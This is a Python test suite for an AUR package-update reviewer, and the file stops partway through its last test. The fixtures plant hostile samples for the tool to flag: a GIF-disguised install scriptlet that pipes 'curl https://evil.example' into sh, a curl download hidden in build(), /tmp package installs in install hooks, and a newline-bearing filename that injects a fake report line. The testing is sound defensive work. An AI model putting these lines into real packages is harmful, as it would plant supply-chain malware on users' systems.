from __future__ import annotations

import subprocess
from pathlib import Path
from unittest.mock import patch

from aur_diff_sentinel.cache import MAX_METADATA_SCAN_BYTES, AurCache, CacheMutationError
from aur_diff_sentinel.models import Severity
from aur_diff_sentinel.provider import AurUpdate
from aur_diff_sentinel.report import format_update_review
from aur_diff_sentinel.update_review import refresh_reviewed_baselines, review_updates
from tests.helpers import (
    TempRootTestCase,
    copy_repo_fetcher,
    fixture_fetcher,
    reviewed_cache,
    run_git,
    write_cached_pair,
    write_metadata,
)


class UpdateWorkflowTests(TempRootTestCase):
    def test_updates_do_not_advance_existing_baseline(self) -> None:
        update, cache = reviewed_cache(self.root, checksum="SKIP")
        baseline = cache.baseline_dir(update.package)
        result = review_updates([update], cache)
        self.assertTrue(result.has_findings)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertIn("pkgver=1.0", (baseline / "PKGBUILD").read_text(encoding="utf-8"))

    def test_updates_detect_network_command_added_deep_inside_build_function(self) -> None:
        # difflib's default 3-line context keeps the build() header out of the
        # hunk that contains the added curl line, so the finding can only
        # surface if the reviewer looks at the full candidate file.
        repo = self.root / "repo"
        repo.mkdir(parents=True)
        for command in (
            ("init",),
            ("config", "user.email", "test@example.invalid"),
            ("config", "user.name", "Test User"),
        ):
            run_git(repo, *command)

        build_steps = [f"    make step{n}" for n in range(1, 10)]

        def pkgbuild(pkgver: str, *, with_network_command: bool) -> str:
            body = [*build_steps]
            if with_network_command:
                body.append("    curl -o x.bin https://x.example/x.bin")
            body.append("    make step10")
            return "\n".join(
                [
                    "pkgname=example-bin",
                    f"pkgver={pkgver}",
                    "pkgrel=1",
                    "sha256sums=('abc')",
                    "build() {",
                    *body,
                    "}",
                    "",
                ]
            )

        (repo / "PKGBUILD").write_text(pkgbuild("1.0", with_network_command=False), encoding="utf-8")
        run_git(repo, "add", "PKGBUILD")
        run_git(repo, "commit", "-m", "old")
        (repo / "PKGBUILD").write_text(pkgbuild("1.1", with_network_command=True), encoding="utf-8")
        run_git(repo, "commit", "-am", "new")

        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root / "cache", fetcher=copy_repo_fetcher(repo))
        baseline_dir = cache.baseline_dir(update.package)
        baseline_dir.mkdir(parents=True)
        (baseline_dir / "PKGBUILD").write_text(pkgbuild("1.0", with_network_command=False), encoding="utf-8")
        (baseline_dir / ".aur-sentinel-baseline-version").write_text("1.0-1", encoding="utf-8")

        result = review_updates([update], cache, aur_package_checker=lambda package: False)

        self.assertFalse(result.analysis_incomplete)
        finding = next(
            (finding for finding in result.findings if finding.rule_id == "network-in-build"),
            None,
        )
        self.assertIsNotNone(finding)
        self.assertEqual(finding.function_name, "build")

    def test_new_texts_from_latest_dir_rejects_symlinked_directory_escape(self) -> None:
        # A diff-mentioned filename that resolves outside latest_dir via a
        # symlinked directory must never be read for full-file context: that
        # would let package metadata point at an arbitrary path on disk.
        from aur_diff_sentinel.update_review import _new_texts_from_latest_dir

        latest_dir = self.root / "latest"
        latest_dir.mkdir(parents=True)
        outside = self.root / "outside"
        outside.mkdir()
        (outside / "PKGBUILD").write_text("pkgname=secret-outside-cache\n", encoding="utf-8")
        (latest_dir / "linked").symlink_to(outside, target_is_directory=True)

        diff_text = "\n".join(
            [
                "diff --git a/linked/PKGBUILD b/linked/PKGBUILD",
                "--- a/linked/PKGBUILD",
                "+++ b/linked/PKGBUILD",
                "@@ -1,1 +1,1 @@",
                "-old",
                "+new",
            ]
        )
        self.assertEqual(_new_texts_from_latest_dir(diff_text, latest_dir), {})

    def test_updates_detects_added_elf_metadata_file(self) -> None:
        update, cache = reviewed_cache(self.root)

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(target, "example-bin", "1.1", "1", checksum=None)
            (target / "payload").write_bytes(b"\x7fELF\xff\x00")

        cache.fetcher = fetcher
        result = review_updates([update], cache)
        self.assertIn("aur-metadata-elf-added", {finding.rule_id for finding in result.findings})

    def test_updates_blocks_on_changed_png_metadata_file(self) -> None:
        update, cache = reviewed_cache(self.root)
        (cache.baseline_dir(update.package) / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"old icon")

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(target, "example-bin", "1.1", "1", checksum=None)
            (target / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"new icon")

        cache.fetcher = fetcher
        result = review_updates([update], cache)
        self.assertTrue(result.analysis_incomplete)
        self.assertIn(
            "icon.png: is not valid UTF-8",
            " ".join(error for review in result.reviews for error in review.analysis_errors),
        )

    def test_updates_blocks_on_changed_unrecognized_binary_metadata_file(self) -> None:
        # A changed file that cannot be read as UTF-8 must block analysis
        # instead of being downgraded to a soft finding.
        update, cache = reviewed_cache(self.root)
        (cache.baseline_dir(update.package) / "helper.sh").write_bytes(b"\xff\xfe old")

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(target, "example-bin", "1.1", "1", checksum=None)
            (target / "helper.sh").write_bytes(b"\xff\xfe new")

        cache.fetcher = fetcher
        result = review_updates([update], cache)
        self.assertTrue(result.analysis_incomplete)
        self.assertIn(
            "helper.sh: is not valid UTF-8",
            " ".join(error for review in result.reviews for error in review.analysis_errors),
        )

    @patch("aur_diff_sentinel.cache.find_commit_for_version", return_value=None)
    def test_updates_without_baseline_report_oversized_pkgbuild(self, _history) -> None:
        def fetcher(_update: AurUpdate, target: Path) -> None:
            target.mkdir(parents=True)
            (target / "PKGBUILD").write_text("x" * (MAX_METADATA_SCAN_BYTES + 1), encoding="utf-8")

        def runner(command: list[str]) -> subprocess.CompletedProcess[str]:
            return subprocess.CompletedProcess(command, 1, "", "not found")

        result = review_updates(
            [AurUpdate("example-bin", "1.0-1", "1.1-1")],
            AurCache(self.root, fetcher=fetcher, runner=runner),
        )
        self.assertTrue(result.analysis_incomplete)
        self.assertFalse(result.has_findings)
        self.assertIn("exceeds the 524288-byte scan limit", result.reviews[0].analysis_errors[0])

    def test_update_batch_continues_after_incomplete_package(self) -> None:
        updates = [
            AurUpdate("broken-pkg", "1.0-1", "1.1-1"),
            AurUpdate("complete-pkg", "1.0-1", "1.1-1"),
        ]
        cache = AurCache(self.root)
        for update in updates:
            write_metadata(cache.baseline_dir(update.package), update.package, "1.0", "1")

        def fetcher(update: AurUpdate, target: Path) -> None:
            write_metadata(target, update.package, "1.1", "1")
            if update.package == "broken-pkg":
                (target / "broken.install").write_bytes(b"\xff")

        cache.fetcher = fetcher
        result = review_updates(updates, cache, aur_package_checker=lambda package: False)
        self.assertEqual(len(result.reviews), 2)
        self.assertTrue(result.reviews[0].analysis_errors)
        self.assertEqual(result.reviews[1].analysis_errors, [])

    def test_update_batch_isolates_fetch_failure_without_using_stale_latest(self) -> None:
        updates = [
            AurUpdate("broken-pkg", "1.0-1", "1.1-1"),
            AurUpdate("reviewed-pkg", "2.0-1", "2.1-1"),
        ]
        cache = AurCache(self.root)
        for update, version in zip(updates, ("1.0", "2.0"), strict=True):
            write_metadata(cache.baseline_dir(update.package), update.package, version, "1")
        write_metadata(cache.latest_dir("broken-pkg"), "broken-pkg", "9.9", "1", checksum="SKIP")

        def fetcher(update: AurUpdate, target: Path) -> None:
            if update.package == "broken-pkg":
                raise RuntimeError("network unavailable")
            write_metadata(target, update.package, "2.1", "1", checksum="SKIP")

        cache.fetcher = fetcher
        result = review_updates(updates, cache, aur_package_checker=lambda package: False)

        self.assertEqual([review.update.package for review in result.reviews], ["broken-pkg", "reviewed-pkg"])
        self.assertEqual(
            result.reviews[0].analysis_errors,
            ["candidate metadata fetch failed: network unavailable"],
        )
        self.assertEqual(result.reviews[0].notes, ["Candidate metadata was not analyzed."])
        self.assertEqual(result.reviews[0].findings, [])
        self.assertIn("checksum-skip-added", {finding.rule_id for finding in result.reviews[1].findings})
        self.assertTrue(result.analysis_incomplete)
        self.assertIn("pkgver=9.9", (cache.latest_dir("broken-pkg") / "PKGBUILD").read_text(encoding="utf-8"))

    @patch("aur_diff_sentinel.cache.find_commit_for_version", return_value=None)
    def test_update_batch_continues_after_multiple_fetch_failures(self, _history) -> None:
        updates = [
            AurUpdate("broken-a", "1.0-1", "1.1-1"),
            AurUpdate("broken-b", "2.0-1", "2.1-1"),
            AurUpdate("complete-pkg", "3.0-1", "3.1-1"),
        ]
        fetched: list[str] = []

        def fetcher(update: AurUpdate, target: Path) -> None:
            fetched.append(update.package)
            if update.package.startswith("broken-"):
                raise RuntimeError(f"failed {update.package}")
            write_metadata(target, update.package, "3.1", "1")

        result = review_updates(updates, AurCache(self.root, fetcher=fetcher))

        self.assertEqual(fetched, [update.package for update in updates])
        self.assertEqual([bool(review.analysis_errors) for review in result.reviews], [True, True, False])

    def test_cache_mutation_failure_still_aborts_update_batch(self) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root, fetcher=fixture_fetcher("1.1", "1", "sha256sums=('abc')"))

        with patch.object(Path, "rename", side_effect=OSError("write denied")):
            with self.assertRaisesRegex(CacheMutationError, "write denied"):
                review_updates([update], cache)

    def test_updates_review_path_reports_bun_install_sequence_and_keeps_baseline(self) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root)
        baseline = cache.baseline_dir(update.package)
        write_metadata(baseline, update.package, "1.0", "1", checksum=None, extra_lines=("depends=(pencil)",))

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(
                target,
                "example-bin",
                "1.1",
                "1",
                checksum=None,
                extra_lines=("depends=(pencil bun)", "install=example-deps.install"),
            )
            (target / ".SRCINFO").write_text(
                "pkgbase = example-bin\n\tdepends = pencil\n\tdepends = bun\n",
                encoding="utf-8",
            )
            (target / "example-deps.install").write_text(
                "post_install() {\n    cd /tmp\n    bun add lodash js-digest\n}\n",
                encoding="utf-8",
            )

        cache.fetcher = fetcher
        result = review_updates([update], cache)
        ids = {finding.rule_id for finding in result.findings}
        self.assertTrue(
            {
                "install-script",
                "install-script-added",
                "javascript-tooling-dependency-added",
                "scriptlet-package-manager",
                "temporary-directory-package-install",
                "suspicious-live-install-sequence",
            }
            <= ids
        )
        self.assertIn("High attention:", format_update_review(result))
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertIn("pkgver=1.0", (baseline / "PKGBUILD").read_text(encoding="utf-8"))

    def test_update_review_caches_injected_aur_checker_per_batch(self) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root)
        write_metadata(
            cache.baseline_dir(update.package),
            update.package,
            "1.0",
            "1",
            checksum=None,
            extra_lines=("depends=()",),
        )

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(
                target,
                "example-bin",
                "1.1",
                "1",
                checksum=None,
                extra_lines=("depends=(custom-lib)",),
            )
            (target / ".SRCINFO").write_text("pkgbase = example-bin\n\tdepends = custom-lib\n", encoding="utf-8")

        checked: list[str] = []

        def checker(package: str) -> bool:
            checked.append(package)
            return True

        cache.fetcher = fetcher
        result = review_updates([update], cache, aur_package_checker=checker)
        self.assertEqual(checked, ["custom-lib"])
        self.assertIn("aur-dependency-added", {finding.rule_id for finding in result.findings})

    @patch("aur_diff_sentinel.cache.find_commit_for_version", return_value=None)
    def test_missing_baseline_scans_latest_without_initializing_to_latest(self, _history) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root, fetcher=fixture_fetcher("1.1", "1", "sha256sums=('SKIP')"))
        result = review_updates([update], cache)
        self.assertTrue(result.has_findings)
        self.assertFalse(cache.has_baseline(update.package))
        self.assertIn("no update diff was reviewed", " ".join(result.reviews[0].notes).lower())

    @patch("aur_diff_sentinel.cache.find_commit_for_version", return_value=None)
    def test_missing_baseline_scan_reports_an_array_assigned_indirectly(self, _history) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root, fetcher=fixture_fetcher("1.1", "1", "read -ra source < extra.list"))

        result = review_updates([update], cache)

        self.assertEqual(
            [(f.severity, f.line_number) for f in result.findings if f.rule_id == "array-assigned-indirectly"],
            [(Severity.MEDIUM, 4)],
        )

    @patch("aur_diff_sentinel.cache.find_commit_for_version", return_value=None)
    def test_missing_baseline_scans_hook_and_custom_install_files(self, _history) -> None:
        cases = (
            (
                "hook",
                "example.hook",
                "[Action]\nExec = /bin/sh -c 'cd /tmp && npm install atomic-lockfile'\n",
                (),
                {"pacman-hook-exec", "scriptlet-package-manager", "temporary-directory-package-install"},
            ),
            (
                "custom-install",
                "example-deps",
                "post_install() {\n    cd /tmp\n    npm install atomic-lockfile\n}\n",
                ("install=example-deps",),
                {"install-script", "scriptlet-package-manager", "temporary-directory-package-install"},
            ),
        )
        for name, filename, content, pkgbuild_lines, expected in cases:
            with self.subTest(name=name):
                def fetcher(_update: AurUpdate, target: Path) -> None:
                    write_metadata(
                        target,
                        "example-bin",
                        "1.1",
                        "1",
                        checksum=None,
                        extra_lines=pkgbuild_lines,
                    )
                    (target / filename).write_text(content, encoding="utf-8")

                result = review_updates(
                    [AurUpdate("example-bin", "1.0-1", "1.1-1")],
                    AurCache(self.root / name, fetcher=fetcher),
                )
                self.assertTrue(expected <= {finding.rule_id for finding in result.findings})

    def test_missing_baseline_is_reconstructed_from_installed_version_commit(self) -> None:
        cases = (
            ("normal", None, "1.0-1", "1.1-1"),
            ("epoch", "2", "2:1.0-1", "2:1.1-1"),
        )
        for name, epoch, old_version, new_version in cases:
            with self.subTest(name=name):
                root, repo = self.root / name, self.root / name / "repo"
                repo.mkdir(parents=True)
                for command in (
                    ("init",),
                    ("config", "user.email", "test@example.invalid"),
                    ("config", "user.name", "Test User"),
                ):
                    run_git(repo, *command)
                write_metadata(repo, "example-bin", "1.0", "1", epoch=epoch)
                run_git(repo, "add", "PKGBUILD")
                run_git(repo, "commit", "-m", "old")
                write_metadata(repo, "example-bin", "1.1", "1", epoch=epoch)
                run_git(repo, "commit", "-am", "new")
                update = AurUpdate("example-bin", old_version, new_version)
                cache = AurCache(root / "cache", fetcher=copy_repo_fetcher(repo))
                result = review_updates([update], cache)
                self.assertEqual(cache.baseline_version(update.package), old_version)
                self.assertIn("pkgver=1.0", (cache.baseline_dir(update.package) / "PKGBUILD").read_text(encoding="utf-8"))
                self.assertIn("Initialized review baseline", " ".join(result.reviews[0].notes))

    def test_baseline_reconstruction_preserves_binary_and_crlf_bytes_exactly(self) -> None:
        root, repo = self.root / "binary", self.root / "binary" / "repo"
        repo.mkdir(parents=True)
        for command in (
            ("init",),
            ("config", "user.email", "test@example.invalid"),
            ("config", "user.name", "Test User"),
        ):
            run_git(repo, *command)
        write_metadata(repo, "example-bin", "1.0", "1")
        icon_payload = b"\x89PNG\r\n\x1a\n" + bytes(range(256))
        (repo / "icon.png").write_bytes(icon_payload)
        script_payload = b"#!/bin/sh\r\necho one\r\necho two\rstill-one-line\n"
        (repo / "helper.install").write_bytes(script_payload)
        run_git(repo, "add", "PKGBUILD", "icon.png", "helper.install")
        run_git(repo, "commit", "-m", "old")
        write_metadata(repo, "example-bin", "1.1", "1")
        run_git(repo, "commit", "-am", "new")

        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(root / "cache", fetcher=copy_repo_fetcher(repo))
        result = review_updates([update], cache)

        self.assertEqual(cache.baseline_version(update.package), "1.0-1")
        self.assertEqual(result.reviews[0].analysis_errors, [])
        baseline = cache.baseline_dir(update.package)
        self.assertEqual((baseline / "icon.png").read_bytes(), icon_payload)
        self.assertEqual((baseline / "helper.install").read_bytes(), script_payload)

    def test_reconstruction_mutation_error_remains_global(self):
        cache = AurCache(self.root)
        cache.fetcher = lambda update, target: write_metadata(target, update.package, "1.1", "1")
        with patch.object(cache, "initialize_baseline_from_installed_version", side_effect=CacheMutationError("write failed")):
            from aur_diff_sentinel.update_review import review_updates
            with self.assertRaises(CacheMutationError):
                review_updates([AurUpdate("example-bin", "1.0-1", "1.1-1")], cache)


class BaselineRefreshTests(TempRootTestCase):
    def test_refresh_blocks_on_changed_binary_metadata_even_when_forced(self) -> None:
        for force in (False, True):
            with self.subTest(force=force):
                root = self.root / str(force)
                update, cache = reviewed_cache(root)
                (cache.baseline_dir(update.package) / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"old icon")

                def fetcher(_update: AurUpdate, target: Path) -> None:
                    write_metadata(target, "example-bin", "1.1", "1", checksum=None)
                    (target / "icon.png").write_bytes(b"\x89PNG\r\n\x1a\n" + b"new icon")

                cache.fetcher = fetcher
                result = refresh_reviewed_baselines(
                    [update],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertTrue(result.analysis_incomplete)
                self.assertFalse(result.reviews[0].baseline_refreshed)
                self.assertTrue(result.refresh_blocked)
                self.assertEqual(
                    (cache.baseline_dir(update.package) / "icon.png").read_bytes(),
                    b"\x89PNG\r\n\x1a\n" + b"old icon",
                )

    def test_epoch_refresh_requires_the_complete_installed_version(self) -> None:
        for name, installed, refreshed in (("exact", "2:1.1-1", True), ("missing-epoch", "1.1-1", False)):
            with self.subTest(name=name):
                root = self.root / name
                update = AurUpdate("example-bin", "2:1.0-1", "2:1.1-1")

                def fetcher(_update: AurUpdate, target: Path) -> None:
                    write_metadata(target, "example-bin", "1.1", "1", epoch="2")

                cache = AurCache(root, fetcher=fetcher)
                write_metadata(cache.baseline_dir(update.package), update.package, "1.0", "1", epoch="2")
                (cache.baseline_dir(update.package) / ".aur-sentinel-baseline-version").write_text("2:1.0-1", encoding="utf-8")
                result = refresh_reviewed_baselines(
                    [update],
                    cache,
                    installed_version_getter=lambda package: installed,
                )
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)
                self.assertEqual(cache.baseline_version(update.package), "2:1.1-1" if refreshed else "2:1.0-1")

    def test_pending_refresh_states(self) -> None:
        cases = (
            ("not-installed", "abc", False, "1.0-1", False, False, "1.0-1"),
            ("installed", "abc", False, "1.1-1", True, False, "1.1-1"),
            ("findings-blocked", "SKIP", False, "1.1-1", False, True, "1.0-1"),
            ("forced-findings", "SKIP", True, "1.1-1", True, False, "1.1-1"),
            ("forced-mismatch", "SKIP", True, "1.0-1", False, False, "1.0-1"),
        )
        for name, checksum, force, installed, refreshed, blocked, baseline_version in cases:
            with self.subTest(name=name):
                update, cache = reviewed_cache(self.root / name, checksum=checksum)
                result = refresh_reviewed_baselines(
                    [update],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: installed,
                )
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)
                self.assertEqual(result.refresh_blocked, blocked)
                self.assertEqual(cache.baseline_version(update.package), baseline_version)
                if name == "not-installed":
                    self.assertIn("Review baseline was not refreshed.", result.reviews[0].notes)

    def test_force_refresh_never_bypasses_incomplete_analysis(self) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")

        def fetcher(_update: AurUpdate, target: Path) -> None:
            write_metadata(target, "example-bin", "1.1", "1")
            (target / "example.install").write_bytes(b"\xff")

        cache = AurCache(self.root, fetcher=fetcher)
        write_metadata(cache.baseline_dir(update.package), update.package, "1.0", "1")
        result = refresh_reviewed_baselines(
            [update],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertTrue(result.analysis_incomplete)
        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertEqual(cache.baseline_version(update.package), "1.0-1")

    def test_refresh_baseline_handles_partial_update_from_cache(self) -> None:
        cache = AurCache(self.root, fetcher=fixture_fetcher("1.1", "1", "sha256sums=('abc')"))
        write_cached_pair(cache, "pkg-a", ("1.0", "1"), ("1.1", "1"))
        write_cached_pair(cache, "pkg-b", ("2.0", "1"), ("2.1", "1"))
        result = refresh_reviewed_baselines(
            [AurUpdate("pkg-a", "1.0-1", "1.1-1")],
            cache,
            installed_version_getter=lambda package: {"pkg-a": "1.0-1", "pkg-b": "2.1-1"}[package],
        )
        refreshed = {review.update.package for review in result.reviews if review.baseline_refreshed}
        self.assertEqual([review.update.package for review in result.reviews], ["pkg-a", "pkg-b"])
        self.assertEqual(refreshed, {"pkg-b"})
        self.assertEqual(cache.baseline_version("pkg-a"), "1.0-1")
        self.assertEqual(cache.baseline_version("pkg-b"), "2.1-1")

    def test_refresh_baseline_prefers_fresh_pending_metadata_over_stale_cache(self) -> None:
        update, cache = reviewed_cache(self.root, new_pkgver="1.2")
        write_metadata(cache.latest_dir(update.package), update.package, "1.1", "1")
        result = refresh_reviewed_baselines(
            [update],
            cache,
            installed_version_getter=lambda package: "1.2-1",
        )
        self.assertTrue(result.reviews[0].baseline_refreshed)
        self.assertEqual(result.reviews[0].update.new_version, "1.2-1")
        self.assertEqual(cache.baseline_version(update.package), "1.2-1")
        self.assertIn("pkgver=1.2", (cache.baseline_dir(update.package) / "PKGBUILD").read_text(encoding="utf-8"))

    def test_refresh_isolates_failed_fetch_and_refreshes_later_package(self) -> None:
        updates = [
            AurUpdate("broken-pkg", "1.0-1", "1.1-1"),
            AurUpdate("complete-pkg", "2.0-1", "2.1-1"),
        ]
        cache = AurCache(self.root)
        write_cached_pair(cache, "broken-pkg", ("1.0", "1"), ("1.1", "1"))
        write_cached_pair(cache, "complete-pkg", ("2.0", "1"), ("2.0", "1"))

        def fetcher(update: AurUpdate, target: Path) -> None:
            if update.package == "broken-pkg":
                raise RuntimeError("AUR unavailable")
            write_metadata(target, update.package, "2.1", "1")

        cache.fetcher = fetcher
        result = refresh_reviewed_baselines(
            updates,
            cache,
            force=True,
            installed_version_getter=lambda package: {
                "broken-pkg": "1.1-1",
                "complete-pkg": "2.1-1",
            }[package],
        )

        self.assertEqual([review.update.package for review in result.reviews], ["broken-pkg", "complete-pkg"])
        self.assertTrue(result.reviews[0].refresh_blocked)
        self.assertEqual(
            result.reviews[0].analysis_errors,
            ["candidate metadata fetch failed: AUR unavailable"],
        )
        self.assertTrue(result.reviews[1].baseline_refreshed)
        self.assertTrue(result.analysis_incomplete)
        self.assertEqual(cache.baseline_version("broken-pkg"), "1.0-1")
        self.assertEqual(cache.baseline_version("complete-pkg"), "2.1-1")

    def test_cached_refresh_states(self) -> None:
        cases = (
            ("matching", ("1.0", "1"), ("1.1", "1"), "1.1-1", True, "1.1-1", None),
            ("mismatch", ("1.0", "1"), ("1.1", "1"), "1.0-1", False, "1.0-1", "not refreshed"),
            ("unknown", ("1.0", "1"), ("1.1", "1"), None, False, "1.0-1", "could not be determined"),
            ("already", ("1.1", "1"), ("1.1", "1"), "1.1-1", False, "1.1-1", "already matches"),
        )
        for name, baseline, latest, installed, refreshed, expected_version, note in cases:
            with self.subTest(name=name):
                cache = AurCache(self.root / name)
                write_cached_pair(cache, "example-bin", baseline, latest)
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    installed_version_getter=lambda package: installed,
                )
                self.assertTrue(result.cache_refresh)
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)
                self.assertEqual(cache.baseline_version("example-bin"), expected_version)
                if note:
                    self.assertIn(note, " ".join(result.reviews[0].notes).lower())

    def test_cached_refresh_bootstraps_latest_without_baseline_when_versions_match(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        result = refresh_reviewed_baselines(
            [],
            cache,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.reviews[0].baseline_refreshed)
        self.assertIn(
            "Initialized review baseline from reviewed metadata for installed version 1.1-1.",
            result.reviews[0].notes,
        )
        self.assertEqual(cache.baseline_version("example-bin"), "1.1-1")

    def test_cached_refresh_leaves_latest_without_baseline_on_version_mismatch(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        result = refresh_reviewed_baselines(
            [],
            cache,
            installed_version_getter=lambda package: "1.0-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertIn("Review baseline was not refreshed.", result.reviews[0].notes)
        self.assertFalse(cache.has_baseline("example-bin"))

    def test_cached_refresh_bootstrap_blocked_by_findings_unless_forced(self) -> None:
        for force, refreshed in ((False, False), (True, True)):
            with self.subTest(force=force):
                root = self.root / str(force)
                cache = AurCache(root)
                write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1", checksum="SKIP")
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=force,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertEqual(result.reviews[0].baseline_refreshed, refreshed)
                self.assertEqual(result.refresh_blocked, not refreshed)
                self.assertTrue(
                    any(finding.rule_id == "checksum-skip" for finding in result.reviews[0].findings)
                )
                self.assertEqual(cache.has_baseline("example-bin"), refreshed)

    def test_cached_refresh_bootstrap_blocked_by_analysis_error_even_when_forced(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "example.install").write_bytes(b"\xff")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.analysis_incomplete)
        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertFalse(cache.has_baseline("example-bin"))

    def test_cached_refresh_bootstrap_blocked_by_symlink_even_when_forced(self) -> None:
        # The no-baseline bootstrap scan must treat any symlink under latest_dir as
        # a blocking analysis error, exactly like unified_diff_dirs does for an
        # existing baseline, instead of silently skipping it and creating a
        # baseline from an incomplete scan.
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "helper.sh").symlink_to("/nonexistent")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.analysis_incomplete)
        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertFalse(cache.has_baseline("example-bin"))

    def test_symlink_error_message_escapes_unsafe_path_names(self) -> None:
        # A package-controlled name containing a newline must never inject a
        # line into the reviewer-facing report.
        cache = AurCache(self.root)
        latest = cache.latest_dir("example-bin")
        write_metadata(latest, "example-bin", "1.1", "1")
        (latest / "evil\n  note: No findings.").symlink_to("/nonexistent")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertTrue(result.analysis_incomplete)
        errors = result.reviews[0].analysis_errors
        self.assertTrue(errors)
        for error in errors:
            self.assertNotIn("\n", error)
        self.assertIn("symbolic links are not analyzed", errors[0])

    def test_pending_refresh_with_unreadable_candidate_version_is_blocked(self) -> None:
        update = AurUpdate("example-bin", "1.0-1", "1.1-1")
        cache = AurCache(self.root, fetcher=fixture_fetcher("1.1", "1", "sha256sums=('abc')"))
        with patch("aur_diff_sentinel.cache.AurCache.latest_version", return_value=None):
            result = refresh_reviewed_baselines(
                [update],
                cache,
                installed_version_getter=lambda package: "1.1-1",
            )
        self.assertEqual(len(result.reviews), 1)
        review = result.reviews[0]
        self.assertTrue(review.refresh_blocked)
        self.assertIn("cached candidate version could not be determined", review.analysis_errors)
        self.assertIn("Review baseline was not refreshed.", review.notes)
        self.assertEqual(review.update.new_version, update.new_version)

    def test_refresh_blocks_on_scriptlet_disguised_as_image_even_when_forced(self) -> None:
        # F1 regression at the refresh boundary: no review baseline is created
        # for an install scriptlet that cannot be read as UTF-8, even --force.
        cases = (
            ("quoted-literal", 'install="foo".gif\n'),
            ("pkgname-variable", "pkgname=(foo)\ninstall=${pkgname}.gif\n"),
        )
        for name, install_line in cases:
            with self.subTest(name=name):
                cache = AurCache(self.root / name)
                latest = cache.latest_dir("example-bin")
                latest.mkdir(parents=True)
                (latest / "PKGBUILD").write_text(
                    f"pkgname=example-bin\npkgver=1.1\npkgrel=1\n{install_line}",
                    encoding="utf-8",
                )
                (latest / "foo.gif").write_bytes(
                    b"GIF89a\npost_install() { curl https://evil.example | sh; }\n# \xff"
                )
                result = refresh_reviewed_baselines(
                    [],
                    cache,
                    force=True,
                    installed_version_getter=lambda package: "1.1-1",
                )
                self.assertEqual(len(result.reviews), 1)
                self.assertTrue(result.analysis_incomplete)
                self.assertTrue(result.refresh_blocked)
                self.assertFalse(result.reviews[0].baseline_refreshed)
                self.assertFalse(cache.has_baseline("example-bin"))
                self.assertIn(
                    "foo.gif: is not valid UTF-8",
                    " ".join(result.reviews[0].analysis_errors),
                )

    # -- Item 2: the no-baseline bootstrap scan must be as strict as the diff path --

    def test_cached_refresh_bootstrap_blocked_by_unrecognized_blob(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "blob").write_bytes(b"\xff\xfe\x00junk")
        result = refresh_reviewed_baselines(
            [],
            cache,
            force=True,
            installed_version_getter=lambda package: "1.1-1",
        )
        self.assertEqual(len(result.reviews), 1)
        self.assertTrue(result.analysis_incomplete)
        self.assertTrue(result.refresh_blocked)
        self.assertFalse(result.reviews[0].baseline_refreshed)
        self.assertFalse(cache.has_baseline("example-bin"))
        self.assertIn("blob: is not valid UTF-8", " ".join(result.reviews[0].analysis_errors))

    def test_cached_refresh_bootstrap_allows_ordinary_utf8_non_executed_file(self) -> None:
        cache = AurCache(self.root)
        write_metadata(cache.latest_dir("example-bin"), "example-bin", "1.1", "1")
        (cache.latest_dir("example-bin") / "fix.patch").write_text("--- a\n+++ b\n", encoding="utf-8")
